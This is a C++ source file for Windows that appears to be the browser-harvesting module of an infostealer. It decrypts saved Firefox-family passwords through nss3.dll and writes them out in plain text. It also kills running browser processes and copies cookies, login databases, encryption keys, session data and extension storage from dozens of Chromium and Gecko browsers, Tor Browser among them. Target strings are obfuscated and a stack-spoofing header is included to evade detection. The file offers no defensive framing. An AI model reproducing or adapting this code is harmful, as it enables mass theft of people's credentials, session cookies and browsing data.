#include "browsers.h"
#include "crypto.h"
#include "file_utils.h"
#include "sqlite_util.h"
#include <windows.h>
#include <shlobj.h>
#include <fstream>
#include <algorithm>
#include <cctype>
#include <sstream>
#include <string>
#include <vector>
#include <tlhelp32.h>

#include "stack_spoof_api.h"

typedef struct {
    int type;
    unsigned char* data;
    unsigned int len;
} SECItem;

typedef int (*NssInitFn)(const char*);
typedef int (*NssShutdownFn)(void*);
typedef void* (*NssGetSlotFn)(void);
typedef int (*NssDecryptFn)(SECItem*, SECItem*, void*);
typedef void (*NssFreeFn)(void*);

static void append_line(const std::wstring& path, const std::string& line) {
    const std::wstring parent = path.substr(0, path.find_last_of(L"\\/"));
    if (!parent.empty()) ensure_directory(parent);
    HANDLE file = CreateFileW(path.c_str(), FILE_APPEND_DATA, FILE_SHARE_READ,
                              nullptr, OPEN_ALWAYS, FILE_ATTRIBUTE_NORMAL,
                              nullptr);
    if (file == INVALID_HANDLE_VALUE) return;
    const std::string data = line + "\r\n";
    DWORD written = 0;
    WriteFile(file, data.data(), static_cast<DWORD>(data.size()), &written,
              nullptr);
    CloseHandle(file);
}

static std::wstring find_nss3() {
    const wchar_t* candidates[] = {
        L"C:\\Program Files\\Mozilla Firefox\\nss3.dll",
        L"C:\\Program Files (x86)\\Mozilla Firefox\\nss3.dll",
        L"C:\\Program Files\\LibreWolf\\nss3.dll",
        L"C:\\Program Files\\Waterfox\\nss3.dll",
        L"C:\\Program Files\\Zen Browser\\nss3.dll",
        L"C:\\Program Files\\Floorp\\nss3.dll"
    };
    for (const wchar_t* candidate : candidates) {
        if (file_exists(candidate)) return candidate;
    }
    return {};
}

static std::string json_string(const std::string& object,
                               const std::string& key) {
    const std::string marker = "\"" + key + "\"";
    size_t position = object.find(marker);
    if (position == std::string::npos) return {};
    position = object.find(':', position + marker.size());
    if (position == std::string::npos) return {};
    position = object.find('"', position + 1);
    if (position == std::string::npos) return {};
    const size_t end = object.find('"', position + 1);
    if (end == std::string::npos) return {};
    return object.substr(position + 1, end - position - 1);
}

static bool decrypt_nss_value(NssDecryptFn decrypt,
                              NssFreeFn free_item,
                              const std::string& encoded,
                              std::string& plain) {
    const std::vector<BYTE> bytes = b64_decode(encoded);
    if (bytes.empty()) return false;

    SECItem input = {
        0, const_cast<unsigned char*>(bytes.data()),
        static_cast<unsigned int>(bytes.size())
    };
    SECItem output = {};
    if (!decrypt || decrypt(&input, &output, nullptr) != 0 ||
        !output.data || output.len == 0) {
        return false;
    }
    plain.assign(reinterpret_cast<const char*>(output.data), output.len);
    if (free_item) free_item(output.data);
    return true;
}

static std::vector<std::string> parse_login_objects(const std::string& json) {
    std::vector<std::string> objects;
    size_t start = std::string::npos;
    int depth = 0;
    bool in_string = false;
    bool escaped = false;
    for (size_t i = 0; i < json.size(); ++i) {
        const char ch = json[i];
        if (in_string) {
            if (escaped) escaped = false;
            else if (ch == '\\') escaped = true;
            else if (ch == '"') in_string = false;
            continue;
        }
        if (ch == '"') in_string = true;
        else if (ch == '{') {
            if (depth == 0) start = i;
            ++depth;
        } else if (ch == '}' && depth > 0) {
            --depth;
            if (depth == 0 && start != std::string::npos) {
                objects.push_back(json.substr(start, i - start + 1));
                start = std::string::npos;
            }
        }
    }
    return objects;
}

static size_t extract_firefox_passwords_from_profiles(
    const std::vector<std::pair<std::wstring, std::wstring>>& profiles,
    const std::wstring& outDir) {
    const std::wstring nssPath = find_nss3();
    if (nssPath.empty()) return 0;

    HMODULE library =
        LoadLibraryExW(nssPath.c_str(), nullptr, LOAD_WITH_ALTERED_SEARCH_PATH);
    if (!library) return 0;

    NssInitFn init = reinterpret_cast<NssInitFn>(
        GetProcAddress(library, "NSS_Init"));
    NssShutdownFn shutdown = reinterpret_cast<NssShutdownFn>(
        GetProcAddress(library, "NSS_Shutdown"));
    NssGetSlotFn getSlot = reinterpret_cast<NssGetSlotFn>(
        GetProcAddress(library, "PK11_GetInternalKeySlot"));
    NssDecryptFn decrypt = reinterpret_cast<NssDecryptFn>(
        GetProcAddress(library, "PK11SDR_Decrypt"));
    NssFreeFn freeItem = reinterpret_cast<NssFreeFn>(
        GetProcAddress(library, "PORT_Free"));
    if (!init || !getSlot || !decrypt) {
        FreeLibrary(library);
        return 0;
    }

    size_t extracted = 0;
    for (const auto& profile : profiles) {
        std::vector<BYTE> bytes;
        if (!read_all_bytes(join_path(profile.first, L"logins.json"), bytes)) {
            continue;
        }
        const std::string json(bytes.begin(), bytes.end());
        if (init(narrow_utf8(profile.first).c_str()) != 0) continue;

        if (!getSlot()) {
            if (shutdown) shutdown(nullptr);
            continue;
        }
        for (const auto& object : parse_login_objects(json)) {
            const std::string encrypted_user =
                json_string(object, "encryptedUsername");
            const std::string encrypted_password =
                json_string(object, "encryptedPassword");
            if (encrypted_user.empty() || encrypted_password.empty()) continue;

            std::string username;
            std::string password;
            if (!decrypt_nss_value(decrypt, freeItem, encrypted_user, username) ||
                !decrypt_nss_value(decrypt, freeItem, encrypted_password, password)) {
                continue;
            }
            append_line(
                join_path(outDir, L"browser\\firefox_passwords.txt"),
                "[" + narrow_utf8(profile.second) + "] " +
                json_string(object, "hostname") + " | " + username +
                " | " + password);
            ++extracted;
        }
        if (shutdown) shutdown(nullptr);
    }

    FreeLibrary(library);
    return extracted;
}

size_t extract_firefox_passwords(const std::wstring& profile_path,
                                 const std::wstring& out_dir) {
    std::vector<std::pair<std::wstring, std::wstring>> profiles = {
        {profile_path, profile_path}
    };
    return extract_firefox_passwords_from_profiles(profiles, out_dir);
}

// --- Funções de suporte ---
static void kill_process(const std::wstring& exeName) {
    HANDLE hSnap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (hSnap == INVALID_HANDLE_VALUE) return;
    PROCESSENTRY32W pe;
    pe.dwSize = sizeof(pe);
    if (Process32FirstW(hSnap, &pe)) {
        do {
            if (_wcsicmp(pe.szExeFile, exeName.c_str()) == 0) {
                HANDLE hProc = OpenProcess(PROCESS_TERMINATE, FALSE, pe.th32ProcessID);
                if (hProc) {
                    TerminateProcess(hProc, 0);
                    CloseHandle(hProc);
                }
            }
        } while (Process32NextW(hSnap, &pe));
    }
    CloseHandle(hSnap);
    Sleep(1500);
}

static size_t copy_dir_recursive(const std::wstring& src,
                                 const std::wstring& dst) {
    CreateDirectoryW(dst.c_str(), NULL);
    WIN32_FIND_DATAW fd;
    HANDLE hFind = FindFirstFileW((src + L"\\*").c_str(), &fd);
    if (hFind == INVALID_HANDLE_VALUE) return 0;
    size_t copied = 0;
    do {
        if (wcscmp(fd.cFileName, L".") == 0 || wcscmp(fd.cFileName, L"..") == 0) continue;
        if (fd.dwFileAttributes & FILE_ATTRIBUTE_REPARSE_POINT) continue;
        std::wstring srcFile = src + L"\\" + fd.cFileName;
        std::wstring dstFile = dst + L"\\" + fd.cFileName;
        if (fd.dwFileAttributes & FILE_ATTRIBUTE_DIRECTORY) {
            copied += copy_dir_recursive(srcFile, dstFile);
        } else if (CopyFileW(srcFile.c_str(), dstFile.c_str(), FALSE)) {
            ++copied;
        }
    } while (FindNextFileW(hFind, &fd));
    FindClose(hFind);
    return copied;
}

static std::wstring safe_component(std::wstring value) {
    for (wchar_t& ch : value) {
        if (ch == L'\\' || ch == L'/' || ch == L' ' || ch == L':') {
            ch = L'_';
        }
    }
    return value;
}

static bool contains_path(
    const std::vector<std::pair<std::wstring, std::wstring>>& paths,
    const std::wstring& path) {
    for (const auto& item : paths) {
        if (_wcsicmp(item.first.c_str(), path.c_str()) == 0) return true;
    }
    return false;
}

static bool is_sqlite_profile_file(const std::wstring& name) {
    std::wstring lower = name;
    std::transform(lower.begin(), lower.end(), lower.begin(),
                   [](wchar_t ch) {
                       return static_cast<wchar_t>(std::towlower(ch));
                   });
    return lower == XOBFW(L"login data")|| lower == XOBFW(L"login data for account")||
           lower == XOBFW(L"web data")|| lower == L"history" ||
           lower == L"top sites" || lower == XOBFW(L"cookies")||
           lower == XOBFW(L"cookies.sqlite")|| lower == L"places.sqlite" ||
           lower == L"favicons.sqlite" ||
           lower == L"formhistory.sqlite" ||
           lower == L"permissions.sqlite" || lower == L"logins.db" ||
           lower == L"key4.db" || lower == L"cert9.db";
}

static bool copy_profile_file(const std::wstring& source,
                              const std::wstring& destination) {
    if (!file_exists(source)) return false;
    const std::wstring name = source.substr(source.find_last_of(L"\\/") + 1);
    if (name.find(L"-wal") != std::wstring::npos ||
        name.find(L"-shm") != std::wstring::npos ||
        name.find(L"-journal") != std::wstring::npos) {
        std::wstring base = name;
        const size_t suffix = base.find_last_of(L'-');
        if (suffix != std::wstring::npos) base.resize(suffix);
        const std::wstring base_destination =
            destination.substr(0, destination.find_last_of(L"\\/")) +
            L"\\" + base;
        if (file_exists(base_destination)) return false;
    }
    if (is_sqlite_profile_file(name) &&
        backup_sqlite_database(source, destination)) {
        return true;
    }
    return copy_file_if_exists(source, destination);
}

// --- Funções exportadas no browsers.h ---

void copy_full_browser_profile(const std::wstring& name, const std::wstring& userDataPath, const std::wstring& outDir) {
    // Mata o processo do navegador pra liberar os arquivos
    if (name == L"Chrome") kill_process(L"chrome.exe");
    else if (name == L"Edge") kill_process(L"msedge.exe");
    else if (name == L"Brave") kill_process(L"brave.exe");
    else if (name == L"Opera") kill_process(L"opera.exe");

    std::wstring dstBase = outDir + L"\\browsers_full\\" + name;
    (void)copy_dir_recursive(userDataPath, dstBase);
}

size_t grab_firefox(const std::wstring& outDir, size_t* copied_files) {
    if (copied_files) *copied_files = 0;
    wchar_t appdata[MAX_PATH] = {};
    if (!SUCCEEDED(SHGetFolderPathW(nullptr, CSIDL_APPDATA, nullptr, 0,
                                    appdata))) {
        return 0;
    }
    const std::wstring desktop =
        get_known_folder(CSIDL_DESKTOPDIRECTORY);
    std::vector<std::pair<std::wstring, std::wstring>> profiles;
    const std::wstring roaming(appdata);
    struct Family {
        const wchar_t* name;
        std::wstring base;
    };
    const std::vector<Family> families = {
        {L"Firefox", join_path(roaming, L"Mozilla\\Firefox")},
        {L"LibreWolf", join_path(roaming, L"LibreWolf")},
        {L"Waterfox", join_path(roaming, L"Waterfox")},
        {L"WaterfoxClassic",
         join_path(roaming, L"Moonchild Productions\\Waterfox")},
        {L"Zen", join_path(roaming, L"Zen")},
        {L"Floorp", join_path(roaming, L"Floorp")},
        {L"PaleMoon",
         join_path(roaming, L"Moonchild Productions\\Pale Moon")},
        {L"Basilisk",
         join_path(roaming, L"Moonchild Productions\\Basilisk")},
        {L"SeaMonkey", join_path(roaming, L"Mozilla\\SeaMonkey")},
        {L"Mullvad", join_path(roaming, L"Mullvad\\Mullvad Browser")},
        {L"TorBrowser",
         join_path(desktop,
                   L"Tor Browser\\Browser\\TorBrowser\\Data\\Browser")}
    };
    size_t files_copied = 0;

    for (const auto& family : families) {
        const std::wstring familyRoot = family.base;
        if (familyRoot.empty()) continue;
        const std::wstring profilesRoot = join_path(familyRoot, L"Profiles");
        std::vector<std::wstring> roots;
        if (directory_exists(profilesRoot)) {
            roots.push_back(profilesRoot);
        } else if (directory_exists(familyRoot)) {
            roots.push_back(familyRoot);
        }

        for (const std::wstring& base : roots) {
            WIN32_FIND_DATAW fd = {};
            HANDLE h = FindFirstFileW(join_path(base, L"*").c_str(), &fd);
            if (h == INVALID_HANDLE_VALUE) continue;
            do {
                if (!(fd.dwFileAttributes & FILE_ATTRIBUTE_DIRECTORY) ||
                    (fd.dwFileAttributes & FILE_ATTRIBUTE_REPARSE_POINT) ||
                    fd.cFileName[0] == L'.') {
                    continue;
                }
                const std::wstring source = join_path(base, fd.cFileName);
                if ((!file_exists(join_path(source, L"logins.json")) &&
                     !file_exists(join_path(source, XOBFW(L"cookies.sqlite"))) &&
                     !file_exists(join_path(source, L"places.sqlite"))) ||
                    contains_path(profiles, source)) {
                    continue;
                }

                const std::wstring destination = join_path(
                    outDir, std::wstring(L"FF_") + family.name + L"_" +
                                fd.cFileName);
                if (!ensure_directory(destination)) continue;
                profiles.emplace_back(
                    source, std::wstring(family.name) + L"/" + fd.cFileName);

                const std::vector<std::wstring> files = {
                    XOBFW(L"cookies.sqlite"), XOBFW(L"cookies.sqlite-wal"),
                    XOBFW(L"cookies.sqlite-shm"), L"logins.json", L"logins.db",
                    L"key4.db", L"cert9.db", L"pkcs11.txt", L"prefs.js",
                    L"permissions.sqlite", L"places.sqlite",
                    L"places.sqlite-wal", L"places.sqlite-shm",
                    L"favicons.sqlite", L"formhistory.sqlite",
                    L"webappsstore.sqlite", L"sessionstore.jsonlz4",
                    L"recovery.jsonlz4", L"recovery.baklz4",
                    L"extensions.json", L"extension-preferences.json",
                    L"addonStartup.json.lz4"
                };
                for (const auto& file : files) {
                    if (copy_profile_file(join_path(source, file),
                                          join_path(destination, file))) {
                        ++files_copied;
                    }
                }
                files_copied += copy_directory(
                    join_path(source, L"sessionstore-backups"),
                    join_path(destination, L"sessionstore-backups"));
                files_copied += copy_directory(
                    join_path(source, L"browser-extension-data"),
                    join_path(destination, L"browser-extension-data"));
                files_copied += copy_directory(
                    join_path(source, L"storage\\default"),
                    join_path(destination, L"storage\\default"));
                files_copied += copy_directory(
                    join_path(source, L"extensions"),
                    join_path(destination, L"extensions"));
            } while (FindNextFileW(h, &fd));
            FindClose(h);
        }

        if (file_exists(join_path(familyRoot, XOBFW(L"cookies.sqlite"))) &&
            !contains_path(profiles, familyRoot)) {
            const std::wstring destination =
                join_path(outDir, std::wstring(L"FF_") + family.name +
                                      L"_profile");
            if (!ensure_directory(destination)) continue;
            profiles.emplace_back(familyRoot,
                                  std::wstring(family.name) + L"/profile");
            const std::vector<std::wstring> files = {
                XOBFW(L"cookies.sqlite"), L"logins.json", L"key4.db",
                L"cert9.db", L"prefs.js", L"places.sqlite"
            };
            for (const auto& file : files) {
                if (copy_profile_file(join_path(familyRoot, file),
                                      join_path(destination, file))) {
                    ++files_copied;
                }
            }
        }
    }
    if (copied_files) *copied_files = files_copied;
    return extract_firefox_passwords_from_profiles(profiles, outDir);
}

size_t grab_chromium_profiles(const std::wstring& outDir) {
    wchar_t roamingPath[MAX_PATH] = {};
    wchar_t localPath[MAX_PATH] = {};
    if (FAILED(SHGetFolderPathW(nullptr, CSIDL_APPDATA, nullptr, 0,
                                roamingPath)) ||
        FAILED(SHGetFolderPathW(nullptr, CSIDL_LOCAL_APPDATA, nullptr, 0,
                                localPath))) {
        return 0;
    }
    const std::wstring roaming(roamingPath);
    const std::wstring local(localPath);
    size_t files_copied = 0;

    struct Browser {
        const wchar_t* name = nullptr;
        std::wstring base;
    };
    std::vector<Browser> browsers = {
        {L"Chrome", join_path(local, XOBFW(L"Google\\Chrome\\User Data"))},
        {L"Chrome Beta",
         join_path(local, XOBFW(L"Google\\Chrome Beta\\User Data"))},
        {L"Chrome Dev",
         join_path(local, XOBFW(L"Google\\Chrome Dev\\User Data"))},
        {L"Chrome Canary",
         join_path(local, XOBFW(L"Google\\Chrome SxS\\User Data"))},
        {L"Edge", join_path(local, XOBFW(L"Microsoft\\Edge\\User Data"))},
        {L"Edge Beta",
         join_path(local, XOBFW(L"Microsoft\\Edge Beta\\User Data"))},
        {L"Edge Dev",
         join_path(local, XOBFW(L"Microsoft\\Edge Dev\\User Data"))},
        {L"Edge Canary",
         join_path(local, XOBFW(L"Microsoft\\Edge SxS\\User Data"))},
        {L"Brave", join_path(local, XOBFW(L"BraveSoftware\\Brave-Browser\\User Data"))},
        {L"Brave Beta",
         join_path(local, XOBFW(L"BraveSoftware\\Brave-Browser-Beta\\User Data"))},
        {L"Brave Nightly",
         join_path(local, XOBFW(L"BraveSoftware\\Brave-Browser-Nightly\\User Data"))},
        {L"Vivaldi", join_path(local, XOBFW(L"Vivaldi\\User Data"))},
        {L"Yandex", join_path(local, XOBFW(L"Yandex\\YandexBrowser\\User Data"))},
        {L"Chromium", join_path(local, XOBFW(L"Chromium\\User Data"))},
        {L"Opera", join_path(roaming, L"Opera Software\\Opera Stable")},
        {L"Opera", join_path(local, L"Opera Software\\Opera Stable")},
        {L"Opera GX", join_path(roaming, L"Opera Software\\Opera GX Stable")},
        {L"Opera GX", join_path(local, L"Opera Software\\Opera GX Stable")},
        {L"Avast Secure Browser",
         join_path(local, XOBFW(L"AVAST Software\\Browser\\User Data"))},
        {L"AVG Secure Browser",
         join_path(local, XOBFW(L"AVG\\Browser\\User Data"))},
        {L"Comodo Dragon",
         join_path(local, XOBFW(L"Comodo\\Dragon\\User Data"))},
        {L"SRWare Iron", join_path(local, XOBFW(L"SRWare Iron\\User Data"))},
        {L"Slimjet", join_path(local, XOBFW(L"Slimjet\\User Data"))},
        {L"CocCoc", join_path(local, XOBFW(L"CocCoc\\Browser\\User Data"))},
        {L"Epic Privacy Browser",
         join_path(local, XOBFW(L"Epic Privacy Browser\\User Data"))},
        {L"360 Chrome", join_path(local, XOBFW(L"360Chrome\\Chrome\\User Data"))}
    };

    const std::vector<std::wstring> files = {
        XOBFW(L"Login Data"), XOBFW(L"Login Data-journal"),
        XOBFW(L"Login Data For Account"), XOBFW(L"Login Data For Account-journal"),
        XOBFW(L"Web Data"), XOBFW(L"Web Data-journal"),
        L"Preferences", L"Secure Preferences", L"Bookmarks",
        L"History", L"History-journal", L"History-wal", L"History-shm",
        L"Top Sites", L"Top Sites-journal", L"Visited Links",
        XOBFW(L"Network\\Cookies"), XOBFW(L"Network\\Cookies-journal"),
        XOBFW(L"Network\\Cookies-wal"), XOBFW(L"Network\\Cookies-shm"),
        XOBFW(L"Network\\Network Persistent State"),
        XOBFW(L"Network\\TransportSecurity")};

    for (const auto& browser : browsers) {
        if (!directory_exists(browser.base)) continue;

        std::vector<std::pair<std::wstring, std::wstring>> profiles;
        if (file_exists(join_path(browser.base, L"Preferences")) ||
            file_exists(join_path(browser.base, XOBFW(L"Login Data"))) ||
            directory_exists(join_path(browser.base, XOBFW(L"Network")))) {
            profiles.emplace_back(browser.base, L"Default");
        } else {
            WIN32_FIND_DATAW fd = {};
            HANDLE h =
                FindFirstFileW(join_path(browser.base, L"*").c_str(), &fd);
            if (h == INVALID_HANDLE_VALUE) continue;
            do {
                if (!(fd.dwFileAttributes & FILE_ATTRIBUTE_DIRECTORY) ||
                    (fd.dwFileAttributes & FILE_ATTRIBUTE_REPARSE_POINT)) {
                    continue;
                }
                const std::wstring profileName(fd.cFileName);
                if (profileName == L"Default" ||
                    profileName.find(L"Profile ") == 0) {
                    profiles.emplace_back(
                        join_path(browser.base, profileName), profileName);
                }
            } while (FindNextFileW(h, &fd));
            FindClose(h);
        }

        for (const auto& profile : profiles) {
            const std::wstring& source = profile.first;
            const std::wstring& profileName = profile.second;
            const std::wstring destination =
                join_path(outDir, L"browser\\raw\\" +
                                      safe_component(browser.name) + L"\\" +
                                      safe_component(profileName));
            for (const auto& file : files) {
                if (copy_profile_file(join_path(source, file),
                                      join_path(destination, file))) {
                    ++files_copied;
                }
            }
            if (copy_file_if_exists(join_path(browser.base, XOBFW(L"Local State")),
                                    join_path(destination, XOBFW(L"Local State")))) {
                ++files_copied;
            }
            files_copied += copy_directory(
                join_path(source, L"Local Extension Settings"),
                join_path(destination, L"Local Extension Settings"));
            files_copied += copy_directory(
                join_path(source, L"Local Storage\\leveldb"),
                join_path(destination, L"Local Storage\\leveldb"));
            files_copied += copy_directory(
                join_path(source, L"Session Storage"),
                join_path(destination, L"Session Storage"));
            files_copied += copy_directory(
                join_path(source, L"Sessions"),
                join_path(destination, L"Sessions"));
            files_copied += copy_directory(
                join_path(source, L"Extensions"),
                join_path(destination, L"Extensions"));
            files_copied += copy_directory(
                join_path(source, L"Extension Rules"),
                join_path(destination, L"Extension Rules"));
            files_copied += copy_directory(
                join_path(source, L"Extension State"),
                join_path(destination, L"Extension State"));
        }
    }
    return files_copied;
}
